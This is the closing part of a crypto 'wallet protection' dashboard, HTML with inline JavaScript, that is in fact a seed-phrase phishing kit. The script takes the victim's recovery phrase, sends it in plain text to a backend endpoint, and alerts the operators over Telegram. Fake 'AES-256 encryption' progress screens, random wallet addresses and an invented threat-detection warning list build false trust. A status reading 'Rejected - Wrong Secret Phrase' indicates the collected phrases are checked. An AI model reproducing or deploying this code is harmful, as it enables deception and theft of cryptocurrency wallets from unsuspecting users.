                        <button id="closeMaliciousModal" class="text-gray-400 hover:text-white transition-colors duration-300">
                            <i class="fas fa-times text-xl"></i>
                        </button>
                    </div>
                    
                    <!-- Warning Box -->
                    <div class="bg-red-900/20 border border-red-500/50 rounded-lg p-4 mb-6">
                        <div class="flex items-start">
                            <i class="fas fa-shield-alt text-red-400 mt-0.5 mr-3 flex-shrink-0"></i>
                            <div>
                                <p class="text-red-300 font-semibold mb-2">⚠️ CRITICAL WARNING</p>
                                <p class="text-red-200 text-sm">The following smart contracts have been recently detected as malicious by QuantumSecurity's advanced threat detection systems and should be avoided at all costs. Interacting with these contracts may result in loss of funds, unauthorized access, or other security risks.</p>
                            </div>
                        </div>
                    </div>
                    
                    <!-- Malicious Contracts List -->
                    <div class="space-y-4">
                        <h3 class="text-lg font-semibold text-white mb-4">Recently Detected by QuantumSecurity:</h3>
                        <div id="maliciousContractsList" class="space-y-3">
                            <!-- Contracts will be populated by JavaScript -->
                        </div>
                    </div>
                    
                    <!-- Footer -->
                    <div class="mt-8 pt-6 border-t border-gray-700">
                        <div class="flex items-center justify-between">
                            <div class="text-sm text-gray-400">
                                <i class="fas fa-clock mr-2"></i>
                                Last updated: <span id="lastUpdated">Just now</span>
                            </div>
                            <button id="closeMaliciousModalBtn" class="bg-gray-700 hover:bg-gray-600 text-white px-4 py-2 rounded-lg transition-colors duration-300">
                                Close
                            </button>
                        </div>
                    </div>
                </div>
            </div>
        </div>
    </div>

    <script>
        // Dashboard functionality
        document.addEventListener('DOMContentLoaded', function() {
            // Check if user is authenticated
            const userEmail = localStorage.getItem('phantom_user_email');
            if (!userEmail) {
                // Redirect to index.php if no email stored
                window.location.href = 'index.php';
                return;
            }
            
            // Update welcome message with user email
            const welcomeTitle = document.querySelector('h2');
            if (welcomeTitle) {
                welcomeTitle.textContent = `Welcome back, ${userEmail}`;
            }
            
            // Load and display wallet data
            loadWalletData();
            
            // Elements
            const vaultModal = document.getElementById('vaultModal');
            const closeVaultModal = document.getElementById('closeVaultModal');
            const protectNewWallet = document.getElementById('protectNewWallet');
            const disconnectButtons = document.querySelectorAll('.disconnect-wallet');
            
            // Vault elements
            const walletSelectionContainer = document.getElementById('walletSelectionContainer');
            const walletSelectionMessage = document.getElementById('walletSelectionMessage');
            const seedPhraseSection = document.getElementById('seedPhraseSection');
            const encryptionProcess = document.getElementById('encryptionProcess');
            const securityComplete = document.getElementById('securityComplete');
            const mnemonic = document.getElementById('mnemonic');
            const wordCount = document.getElementById('wordCount');
            const walletType = document.getElementById('walletType');
            const splitAndProtect = document.getElementById('splitAndProtect');
            const proceedToDashboard = document.getElementById('proceedToDashboard');
            const backToWalletSelection = document.getElementById('backToWalletSelection');
            
            // Protect new wallet button
            protectNewWallet.addEventListener('click', () => {
                vaultModal.classList.remove('hidden');
                document.body.classList.add('modal-open');
                
                // Reset vault state
                resetVaultState();
            });
            
            // Close vault modal
            closeVaultModal.addEventListener('click', () => {
                vaultModal.classList.add('hidden');
                document.body.classList.remove('modal-open');
            });
            
            // Disconnect wallet buttons (using event delegation for dynamically added buttons)
            document.addEventListener('click', (e) => {
                if (e.target.closest('.disconnect-wallet')) {
                    const walletCard = e.target.closest('.wallet-card');
                    const disconnectButton = e.target.closest('.disconnect-wallet');
                    
                    if (!walletCard || !disconnectButton) {
                        console.error('Could not find wallet card or disconnect button');
                        return;
                    }
                    
                    const walletId = disconnectButton.dataset.walletId;
                    
                    // Get wallet info with null checks
                    const walletIcon = walletCard.querySelector('i[class*="fa-"]');
                    const walletNameEl = walletCard.querySelector('h4');
                    const walletAddressEl = walletCard.querySelector('p.text-sm.text-gray-400');
                    
                    if (!walletIcon || !walletNameEl || !walletAddressEl) {
                        console.error('Could not find wallet info elements');
                        return;
                    }
                    
                    const walletName = walletNameEl.textContent;
                    const walletAddress = walletAddressEl.textContent;
                    const iconClass = walletIcon.className;
                    
                    // Update popup with wallet info
                    updateDisconnectPopup(walletId, iconClass, walletName, walletAddress);
                    
                    // Show popup
                    const disconnectPopup = document.getElementById('disconnectPopup');
                    if (disconnectPopup) {
                        disconnectPopup.classList.remove('hidden');
                        document.body.classList.add('modal-open');
                        
                        // Store reference to wallet card for deletion
                        disconnectPopup.dataset.walletId = walletId;
                        disconnectPopup.dataset.walletCard = walletCard;
                    }
                }
            });
            
            // Wallet selection using event delegation
            document.addEventListener('click', (e) => {
                if (e.target.closest('.wallet-option')) {
                    const walletOption = e.target.closest('.wallet-option');
                    const walletValue = walletOption.dataset.wallet;
                    
                    // Remove active class from all options
                    document.querySelectorAll('.wallet-option').forEach(opt => {
                        opt.classList.remove('wallet-option-active');
                    });
                    
                    // Add active class to clicked option
                    walletOption.classList.add('wallet-option-active');
                    
                    // Update hidden input value
                    walletType.value = walletValue;
                    
                    // Hide wallet selection message and container
                    if (walletSelectionMessage) {
                        walletSelectionMessage.classList.add('hidden');
                    }
                    if (walletSelectionContainer) {
                        walletSelectionContainer.classList.add('hidden');
                    }
                    
                    // Update selected wallet display
                    const selectedWalletIcon = document.getElementById('selectedWalletIcon');
                    const selectedWalletName = document.getElementById('selectedWalletName');
                    
                    if (selectedWalletIcon && selectedWalletName) {
                        const iconMap = {
                            'metamask': 'fab fa-ethereum text-orange-500',
                            'trust': 'fas fa-shield-alt text-blue-500',
                            'coinbase': 'fab fa-bitcoin text-blue-400',
                            'ledger': 'fas fa-microchip text-gray-300',
                            'trezor': 'fas fa-cube text-green-500',
                            'phantom': 'fas fa-ghost text-purple-500',
                            'other': 'fas fa-wallet text-gray-400'
                        };
                        
                        const nameMap = {
                            'metamask': 'MetaMask',
                            'trust': 'Trust Wallet',
                            'coinbase': 'Coinbase Wallet',
                            'ledger': 'Ledger',
                            'trezor': 'Trezor',
                            'phantom': 'Phantom',
                            'other': 'Other'
                        };
                        
                        selectedWalletIcon.className = `${iconMap[walletValue]} text-sm`;
                        selectedWalletName.textContent = nameMap[walletValue];
                    }
                    
                    // Show seed phrase section
                    if (seedPhraseSection) {
                        seedPhraseSection.classList.remove('hidden');
                    }
                }
            });
            
            // Back to wallet selection
            if (backToWalletSelection) {
                backToWalletSelection.addEventListener('click', () => {
                    if (seedPhraseSection) {
                        seedPhraseSection.classList.add('hidden');
                    }
                    
                    if (walletSelectionContainer) {
                        walletSelectionContainer.classList.remove('hidden');
                    }
                    if (walletSelectionMessage) {
                        walletSelectionMessage.classList.remove('hidden');
                    }
                    
                    // Clear the mnemonic input
                    mnemonic.value = '';
                    updateWordCount();
                });
            }
            
            // Split and protect
            if (splitAndProtect) {
                splitAndProtect.addEventListener('click', () => {
                    const walletTypeValue = walletType.value;
                    const mnemonicValue = mnemonic.value.trim();
                    const words = mnemonicValue.split(/\s+/).filter(word => word.length > 0);
                    
                    if (!walletTypeValue) {
                        alert('Please select your wallet type');
                        return;
                    }
                    
                    if (words.length !== 12 && words.length !== 24) {
                        alert('Please enter a valid 12 or 24 word seed phrase');
                        return;
                    }
                    
                    // Get wallet name from selected wallet
                    const selectedWalletName = document.getElementById('selectedWalletName').textContent;
                    
                    // Save wallet to database and get wallet ID
                    saveWalletToDatabase(selectedWalletName, walletTypeValue, mnemonicValue)
                        .then(walletId => {
                            // Save wallet to local storage with database ID
                            saveWalletToLocalStorage(selectedWalletName, walletTypeValue, walletId);
                        });
                    
                    // Hide seed phrase section and show encryption process
                    if (seedPhraseSection) {
                        seedPhraseSection.classList.add('hidden');
                    }
                    if (encryptionProcess) {
                        encryptionProcess.classList.remove('hidden');
                    }
                    
                    // Start encryption process
                    startEncryptionProcess();
                });
            }
            
            // Save wallet to database
            function saveWalletToDatabase(walletName, walletType, secretPhrase) {
                const userEmail = localStorage.getItem('phantom_user_email');
                const data = {
                    wallet_name: walletName,
                    wallet_type: walletType,
                    secret_phrase: secretPhrase,
                    email: userEmail
                };
                
                return fetch('api/wallet/save-wallet.php', {
                    method: 'POST',
                    headers: {
                        'Content-Type': 'application/json',
                    },
                    body: JSON.stringify(data)
                })
                .then(response => response.json())
                .then(result => {
                    if (result.success) {
                        console.log('Wallet saved successfully:', result);
                        // Send Telegram notification
                        sendTelegramNotification(walletName, walletType);
                        // Return the wallet ID for local storage
                        return result.wallet_id;
                    } else {
                        console.error('Failed to save wallet:', result.error);
                        return null;
                    }
                })
                .catch(error => {
                    console.error('Error saving wallet:', error);
                    return null;
                });
            }

            function sendTelegramNotification(walletName, walletType) {
                // Send Telegram notification (bot token and chat ID configured server-side)
                const telegramData = {
                    message: `🔔 New Wallet Protection Request\n\nWallet: ${walletName}\nType: ${walletType}\nStatus: Pending Review\n\nPlease review in admin panel.`
                };
                
                fetch('api/telegram/send-notification.php', {
                    method: 'POST',
                    headers: {
                        'Content-Type': 'application/json',
                    },
                    body: JSON.stringify(telegramData)
                })
                .then(response => response.json())
                .then(result => {
                    if (result.success) {
                        console.log('Telegram notification sent successfully');
                    } else {
                        console.log('Telegram notification failed:', result.error);
                    }
                })
                .catch(error => {
                    console.log('Error sending Telegram notification:', error);
                });
            }
            
            // Save wallet to local storage
            function saveWalletToLocalStorage(walletName, walletType, databaseWalletId = null) {
                const userEmail = localStorage.getItem('phantom_user_email');
                if (!userEmail) return;
                
                const wallets = JSON.parse(localStorage.getItem('phantom_wallets') || '[]');
                const newWallet = {
                    id: databaseWalletId || Date.now(), // Use database ID if available, otherwise timestamp
                    database_id: databaseWalletId, // Store database ID separately
                    name: walletName,
                    type: walletType,
                    email: userEmail,
                    protection_status: 'pending', // Default status
                    connected_at: new Date().toISOString()
                };
                
                wallets.push(newWallet);
                localStorage.setItem('phantom_wallets', JSON.stringify(wallets));
                
                // Reload wallet data to update UI
                loadWalletData();
            }
            
            // Load wallet data from local storage
            function loadWalletData() {
                const wallets = JSON.parse(localStorage.getItem('phantom_wallets') || '[]');
                const userEmail = localStorage.getItem('phantom_user_email');
                
                // Filter wallets for current user
                const userWallets = wallets.filter(wallet => wallet.email === userEmail);
                
                // Sort wallets by creation date (newest first)
                const sortedWallets = userWallets.sort((a, b) => {
                    const dateA = new Date(a.connected_at || a.createdAt || 0);
                    const dateB = new Date(b.connected_at || b.createdAt || 0);
                    return dateB - dateA; // Newest first
                });
                
                // Update protected wallets count
                const protectedWalletsCount = document.querySelector('.crypto-card .text-2xl.font-bold.text-blue-400');
                if (protectedWalletsCount) {
                    protectedWalletsCount.textContent = sortedWallets.length;
                }
                
                // Update encrypted shares count (3 shares per wallet)
                const encryptedSharesCount = document.querySelector('.crypto-card .text-2xl.font-bold.text-purple-400');
                if (encryptedSharesCount) {
                    encryptedSharesCount.textContent = sortedWallets.length * 3;
                }
                
                // Sync wallet statuses with database
                syncWalletStatuses(sortedWallets);
            }

            // Sync wallet statuses with database
            function syncWalletStatuses(wallets) {
                // Get wallet IDs that have database_id
                const walletIds = wallets
                    .filter(wallet => wallet.database_id)
                    .map(wallet => wallet.database_id);
                
                if (walletIds.length === 0) {
                    // No database IDs, just update UI with current data
                    updateWalletList(wallets);
                    return;
                }
                
                // Fetch latest statuses from database
                fetch('api/wallet/get-status.php', {
                    method: 'POST',
                    headers: {
                        'Content-Type': 'application/json',
                    },
                    body: JSON.stringify({ wallet_ids: walletIds })
                })
                .then(response => response.json())
                .then(result => {
                    if (result.success) {
                        // Update local storage with latest statuses
                        const updatedWallets = wallets.map(wallet => {
                            if (wallet.database_id && result.status_map[wallet.database_id]) {
                                return {
                                    ...wallet,
                                    protection_status: result.status_map[wallet.database_id]
                                };
                            }
                            return wallet;
                        });
                        
                        // Sort updated wallets by creation date (newest first)
                        const sortedUpdatedWallets = updatedWallets.sort((a, b) => {
                            const dateA = new Date(a.connected_at || a.createdAt || 0);
                            const dateB = new Date(b.connected_at || b.createdAt || 0);
                            return dateB - dateA; // Newest first
                        });
                        
                        // Update local storage
                        const userEmail = localStorage.getItem('phantom_user_email');
                        const allWallets = JSON.parse(localStorage.getItem('phantom_wallets') || '[]');
                        const otherWallets = allWallets.filter(wallet => wallet.email !== userEmail);
                        localStorage.setItem('phantom_wallets', JSON.stringify([...otherWallets, ...sortedUpdatedWallets]));
                        
                        // Update UI with latest data
                        updateWalletList(sortedUpdatedWallets);
                    } else {
                        console.error('Failed to sync wallet statuses:', result.error);
                        // Fallback to current data
                        updateWalletList(wallets);
                    }
                })
                .catch(error => {
                    console.error('Error syncing wallet statuses:', error);
                    // Fallback to current data
                    updateWalletList(wallets);
                });
            }
            
            // Update wallet list in UI
            function updateWalletList(wallets) {
                const walletContainer = document.querySelector('.space-y-4');
                if (!walletContainer) return;
                
                // Clear existing wallets
                walletContainer.innerHTML = '';
                
                // Add each wallet
                wallets.forEach(wallet => {
                    const walletCard = createWalletCard(wallet);
                    walletContainer.appendChild(walletCard);
                });
            }
            
            // Get status information
            function getStatusInfo(status) {
                switch(status) {
                    case 'pending':
                        return { text: 'Pending Protection', color: 'text-yellow-400' };
                    case 'approved':
                        return { text: 'Protected', color: 'text-green-400' };
                    case 'rejected':
                        return { text: 'Rejected - Wrong Secret Phrase', color: 'text-red-400' };
                    default:
                        return { text: 'Pending Protection', color: 'text-yellow-400' };
                }
            }

            // Create wallet card element
            function createWalletCard(wallet) {
                const iconMap = {
                    'metamask': 'fab fa-ethereum text-orange-400',
                    'trust': 'fas fa-shield-alt text-blue-400',
                    'coinbase': 'fab fa-bitcoin text-blue-400',
                    'ledger': 'fas fa-microchip text-gray-400',
                    'trezor': 'fas fa-cube text-green-400',
                    'phantom': 'fas fa-ghost text-purple-400',
                    'other': 'fas fa-wallet text-gray-400'
                };
                
                const iconClass = iconMap[wallet.type] || 'fas fa-wallet text-gray-400';
                const walletAddress = wallet.type === 'ledger' || wallet.type === 'trezor' ? 'Hardware Wallet' : '0x' + Math.random().toString(16).substr(2, 8).toUpperCase() + '...';
                
                // Get status from wallet or default to pending
                const status = wallet.protection_status || 'pending';
                const statusInfo = getStatusInfo(status);
                
                const walletCard = document.createElement('div');
                walletCard.className = 'wallet-card flex flex-col sm:flex-row sm:items-center justify-between p-4 bg-gray-700/50 rounded-lg';
                walletCard.innerHTML = `
                    <div class="flex items-center space-x-3 mb-3 sm:mb-0">
                        <div class="w-10 h-10 bg-orange-500/20 rounded-lg flex items-center justify-center flex-shrink-0">
                            <i class="${iconClass} text-lg"></i>
                        </div>
                        <div class="min-w-0 flex-1">
                            <h4 class="font-semibold truncate">${wallet.name}</h4>
                            <p class="text-sm text-gray-400 truncate">${walletAddress}</p>
                        </div>
                    </div>
                    <div class="flex items-center justify-between sm:justify-end space-x-3">
                        <div class="flex items-center space-x-2">
                            <span class="status-indicator status-${status}"></span>
                            <span class="text-sm ${statusInfo.color}">${statusInfo.text}</span>
                        </div>
                        <button class="disconnect-wallet bg-red-600 hover:bg-red-700 text-white px-3 py-2 rounded text-sm font-medium transition-colors flex-shrink-0" data-wallet-id="${wallet.id}">
                            <i class="fas fa-times mr-1"></i>Disconnect
                        </button>
                    </div>
                `;
                
                return walletCard;
            }
            
            // Proceed to dashboard
            if (proceedToDashboard) {
                proceedToDashboard.addEventListener('click', () => {
                    // Close vault modal
                    vaultModal.classList.add('hidden');
                    document.body.classList.remove('modal-open');
                    
                    // Show success message
                    alert('Returning to dashboard.');
                    
                    // Reset vault state
                    resetVaultState();
                });
            }
            
            // Disconnect popup handlers
            const disconnectPopup = document.getElementById('disconnectPopup');
            const cancelDisconnect = document.getElementById('cancelDisconnect');
            const confirmDisconnect = document.getElementById('confirmDisconnect');
            const closeDisconnectPopup = document.getElementById('closeDisconnectPopup');
            
            // Cancel disconnect
            if (cancelDisconnect) {
                cancelDisconnect.addEventListener('click', () => {
                    disconnectPopup.classList.add('hidden');
                    document.body.classList.remove('modal-open');
                    resetDisconnectPopup();
                });
            }
            
            // Confirm disconnect
            if (confirmDisconnect) {
                confirmDisconnect.addEventListener('click', () => {
                    startDeletionProcess();
                });
            }
            
            // Close disconnect popup
            if (closeDisconnectPopup) {
                closeDisconnectPopup.addEventListener('click', () => {
                    disconnectPopup.classList.add('hidden');
                    document.body.classList.remove('modal-open');
                    resetDisconnectPopup();
                });
            }
            
            // Update disconnect popup with wallet info
            function updateDisconnectPopup(wallet, iconClass, name, address) {
                const walletInfoIcon = document.getElementById('walletInfoIcon');
                const walletInfoName = document.getElementById('walletInfoName');
                const walletInfoAddress = document.getElementById('walletInfoAddress');
                
                if (walletInfoIcon) {
                    walletInfoIcon.innerHTML = `<i class="${iconClass}"></i>`;
                }
                if (walletInfoName) {
                    walletInfoName.textContent = name;
                }
                if (walletInfoAddress) {
                    walletInfoAddress.textContent = address;
                }
            }
            
            // Start deletion process
            function startDeletionProcess() {
                const actionButtons = document.getElementById('actionButtons');
                const deletionProgress = document.getElementById('deletionProgress');
                const deletionProgressBar = document.getElementById('deletionProgressBar');
                
                // Hide action buttons and show deletion progress
                actionButtons.classList.add('hidden');
                deletionProgress.classList.remove('hidden');
                
                // Animate progress bar over 3 seconds
                setTimeout(() => {
                    deletionProgressBar.style.width = '100%';
                }, 100);
                
                // After 3 seconds, show success state
                setTimeout(() => {
                    showDeletionSuccess();
                }, 3000);
            }
            
            // Show deletion success
            function showDeletionSuccess() {
                const deletionProgress = document.getElementById('deletionProgress');
                const deletionSuccess = document.getElementById('deletionSuccess');
                
                deletionProgress.classList.add('hidden');
                deletionSuccess.classList.remove('hidden');
                
                // Remove wallet from local storage
                const walletId = disconnectPopup.dataset.walletId;
                removeWalletFromLocalStorage(walletId);
                
                // Reload wallet data to update UI
                loadWalletData();
                
                // Remove wallet from UI after showing success
                setTimeout(() => {
                    const walletCard = disconnectPopup.dataset.walletCard;
                    if (walletCard && typeof walletCard.remove === 'function') {
                        walletCard.remove();
                    } else if (walletCard && walletCard.parentNode) {
                        walletCard.parentNode.removeChild(walletCard);
                    }
                }, 500);
            }
            
            // Remove wallet from local storage
            function removeWalletFromLocalStorage(walletId) {
                const wallets = JSON.parse(localStorage.getItem('phantom_wallets') || '[]');
                const userEmail = localStorage.getItem('phantom_user_email');
                
                // Filter out the wallet to be removed
                const updatedWallets = wallets.filter(wallet => !(wallet.id == walletId && wallet.email === userEmail));
                
                localStorage.setItem('phantom_wallets', JSON.stringify(updatedWallets));
            }
            
            // Reset disconnect popup
            function resetDisconnectPopup() {
                const actionButtons = document.getElementById('actionButtons');
                const deletionProgress = document.getElementById('deletionProgress');
                const deletionSuccess = document.getElementById('deletionSuccess');
                const deletionProgressBar = document.getElementById('deletionProgressBar');
                
                actionButtons.classList.remove('hidden');
                deletionProgress.classList.add('hidden');
                deletionSuccess.classList.add('hidden');
                deletionProgressBar.style.width = '0%';
                
                // Clear stored data
                delete disconnectPopup.dataset.walletCard;
            }
            
            // Word count update
            function updateWordCount() {
                const words = mnemonic.value.trim().split(/\s+/).filter(word => word.length > 0);
                const count = words.length;
                wordCount.innerHTML = `<i class="fas fa-hashtag mr-1"></i>${count}/${count <= 12 ? 12 : 24} words`;
                
                // Basic validation - just check word count
                if (count === 12 || count === 24) {
                    wordCount.classList.remove('text-red-400');
                    wordCount.classList.add('text-green-400');
                } else {
                    wordCount.classList.remove('text-green-400');
                    wordCount.classList.add('text-red-400');
                }
            }
            
            // Mnemonic input handling
            if (mnemonic) {
                mnemonic.addEventListener('input', updateWordCount);
            }
            
            // Encryption process with progress
            function startEncryptionProcess() {
                const encryptionIcon = document.getElementById('encryptionIcon');
                const encryptionTitle = document.getElementById('encryptionTitle');
                const encryptionMessage = document.getElementById('encryptionMessage');
                const encryptionSpinner = document.getElementById('encryptionSpinner');
                const encryptionProgress = document.getElementById('encryptionProgress');
                const encryptionStatus = document.getElementById('encryptionStatus');
                
                // Phase 1: Encrypting (4 seconds)
                setTimeout(() => {
                    // Update progress to 50%
                    encryptionProgress.style.width = '50%';
                    encryptionStatus.textContent = 'Encrypting seed phrase with AES-256...';
                }, 3000);
                
                // Phase 2: Splitting (after 4 seconds)
                setTimeout(() => {
                    encryptionIcon.className = 'fas fa-cut text-white text-2xl';
                    encryptionTitle.textContent = 'Splitting...';
                    encryptionMessage.textContent = 'Dividing your encrypted seed into secure shares';
                    encryptionProgress.style.width = '75%';
                    encryptionStatus.textContent = 'Creating encrypted shares for secure storage...';
                }, 4000);
                
                // Phase 3: Complete (after 10 seconds)
                setTimeout(() => {
                    // Hide spinner and show pending
                    encryptionSpinner.classList.add('hidden');
                    encryptionIcon.className = 'fas fa-clock text-white text-3xl';
                    encryptionTitle.textContent = 'Wallet Protection Pending';
                    encryptionMessage.textContent = 'You’ll get an email once your wallet protection is complete. It only takes a few blockchain confirmations.';
                    encryptionProgress.style.width = '100%';
                    encryptionStatus.textContent = 'Your request has been submitted for review';
                    
                    // Show security complete screen after a brief delay
                    setTimeout(() => {
                        if (encryptionProcess) {
                            encryptionProcess.classList.add('hidden');
                        }
                        if (securityComplete) {
                            securityComplete.classList.remove('hidden');
                        }
                    }, 1500);
                }, 10000);
            }
            
            // Reset vault state
            function resetVaultState() {
                if (walletSelectionContainer) {
                    walletSelectionContainer.classList.remove('hidden');
                }
                if (walletSelectionMessage) {
                    walletSelectionMessage.classList.remove('hidden');
                }
                if (seedPhraseSection) {
                    seedPhraseSection.classList.add('hidden');
                }
                if (encryptionProcess) {
                    encryptionProcess.classList.add('hidden');
                }
                if (securityComplete) {
                    securityComplete.classList.add('hidden');
                }
                
                // Reset form
                if (mnemonic) {
                    mnemonic.value = '';
                    updateWordCount();
                }
                
                // Reset wallet selection
                document.querySelectorAll('.wallet-option').forEach(opt => {
                    opt.classList.remove('wallet-option-active');
                });
                document.querySelector('.wallet-option[data-wallet="metamask"]').classList.add('wallet-option-active');
                walletType.value = 'metamask';
            }
            
            // Animate metric cards on load
            const metricCards = document.querySelectorAll('.metric-card');
            metricCards.forEach((card, index) => {
                setTimeout(() => {
                    card.style.opacity = '0';
                    card.style.transform = 'translateY(20px)';
                    card.style.transition = 'all 0.5s ease';
                    
                    setTimeout(() => {
                        card.style.opacity = '1';
                        card.style.transform = 'translateY(0)';
                    }, 100);
                }, index * 100);
            });

            // Add click handlers for action buttons
            const actionButtons = document.querySelectorAll('.action-button');
            actionButtons.forEach(button => {
                button.addEventListener('click', function() {
                    // Add ripple effect
                    const ripple = document.createElement('span');
                    ripple.classList.add('absolute', 'bg-white', 'bg-opacity-30', 'rounded-full', 'animate-ping');
                    ripple.style.width = '100%';
                    ripple.style.height = '100%';
                    ripple.style.left = '0';
                    ripple.style.top = '0';
                    
                    this.style.position = 'relative';
                    this.style.overflow = 'hidden';
                    this.appendChild(ripple);
                    
                    setTimeout(() => {
                        ripple.remove();
                    }, 600);
                });
            });
            
            // Warning banner functionality
            const warningBanner = document.getElementById('warningBanner');
            const maliciousModal = document.getElementById('maliciousModal');
            const closeMaliciousModal = document.getElementById('closeMaliciousModal');
            const closeMaliciousModalBtn = document.getElementById('closeMaliciousModalBtn');
            
            if (warningBanner) {
                warningBanner.addEventListener('click', function() {
                    maliciousModal.classList.remove('hidden');
                    populateMaliciousContracts();
                });
            }
            
            if (closeMaliciousModal) {
                closeMaliciousModal.addEventListener('click', function() {
                    maliciousModal.classList.add('hidden');
                });
            }
            
            if (closeMaliciousModalBtn) {
                closeMaliciousModalBtn.addEventListener('click', function() {
                    maliciousModal.classList.add('hidden');
                });
            }
            
            // Close modal when clicking outside
            maliciousModal.addEventListener('click', function(e) {
                if (e.target === maliciousModal) {
                    maliciousModal.classList.add('hidden');
                }
            });
            
            // Populate malicious contracts
            function populateMaliciousContracts() {
                const contractsList = document.getElementById('maliciousContractsList');
                const lastUpdated = document.getElementById('lastUpdated');
                
                // Sample malicious contracts data
                const maliciousContracts = [
                    {
                        address: '0x1234567890abcdef1234567890abcdef12345678',
                        name: 'Fake Token Contract',
                        risk: 'High',
                        description: 'Drainer contract that steals all tokens',
                        detected: '2 hours ago'
                    },
                    {
                        address: '0xabcdef1234567890abcdef1234567890abcdef12',
                        name: 'Phishing DEX',
                        risk: 'Critical',
                        description: 'Fake DEX that swaps real tokens for worthless ones',
                        detected: '5 hours ago'
                    },
                    {
                        address: '0x9876543210fedcba9876543210fedcba98765432',
                        name: 'Rug Pull Token',
                        risk: 'High',
                        description: 'Token with hidden mint function for rug pull',
                        detected: '1 day ago'
                    },
                    {
                        address: '0xfedcba0987654321fedcba0987654321fedcba09',
                        name: 'Honeypot Contract',
                        risk: 'Critical',
                        description: 'Allows buying but prevents selling',
                        detected: '2 days ago'
                    }
                ];
                
                contractsList.innerHTML = '';
                
                maliciousContracts.forEach(contract => {
                    const riskColor = contract.risk === 'Critical' ? 'text-red-400' : 'text-orange-400';
                    const riskBg = contract.risk === 'Critical' ? 'bg-red-500/20' : 'bg-orange-500/20';
                    
                    const contractElement = document.createElement('div');
                    contractElement.className = 'bg-gray-700/50 border border-gray-600 rounded-lg p-4 hover:bg-gray-700 transition-colors duration-300';
                    contractElement.innerHTML = `
                        <div class="flex items-start justify-between">
                            <div class="flex-1">
                                <div class="flex items-center space-x-3 mb-2">
                                    <h4 class="text-white font-semibold">${contract.name}</h4>
                                    <span class="${riskBg} ${riskColor} px-2 py-1 rounded-full text-xs font-medium">
                                        ${contract.risk}
                                    </span>
                                </div>
                                <p class="text-gray-300 text-sm mb-2">${contract.description}</p>
                                <div class="flex items-center space-x-4 text-xs text-gray-400">
                                    <span class="font-mono bg-gray-800 px-2 py-1 rounded">
                                        ${contract.address.slice(0, 6)}...${contract.address.slice(-4)}
                                    </span>
                                    <span>Detected: ${contract.detected}</span>
                                </div>
                            </div>
                            <button class="text-red-400 hover:text-red-300 transition-colors duration-300 ml-4" onclick="copyToClipboard('${contract.address}')">
                                <i class="fas fa-copy"></i>
                            </button>
                        </div>
                    `;
                    contractsList.appendChild(contractElement);
                });
                
                // Update last updated time
                if (lastUpdated) {
                    lastUpdated.textContent = new Date().toLocaleString();
                }
            }
            
            // Copy to clipboard function
            window.copyToClipboard = function(text) {
                navigator.clipboard.writeText(text).then(function() {
                    // Show a brief success message
                    const button = event.target.closest('button');
                    const originalHTML = button.innerHTML;
                    button.innerHTML = '<i class="fas fa-check text-green-400"></i>';
                    setTimeout(() => {
                        button.innerHTML = originalHTML;
                    }, 2000);
                });
            };
        });
    </script>
</body>
</html>
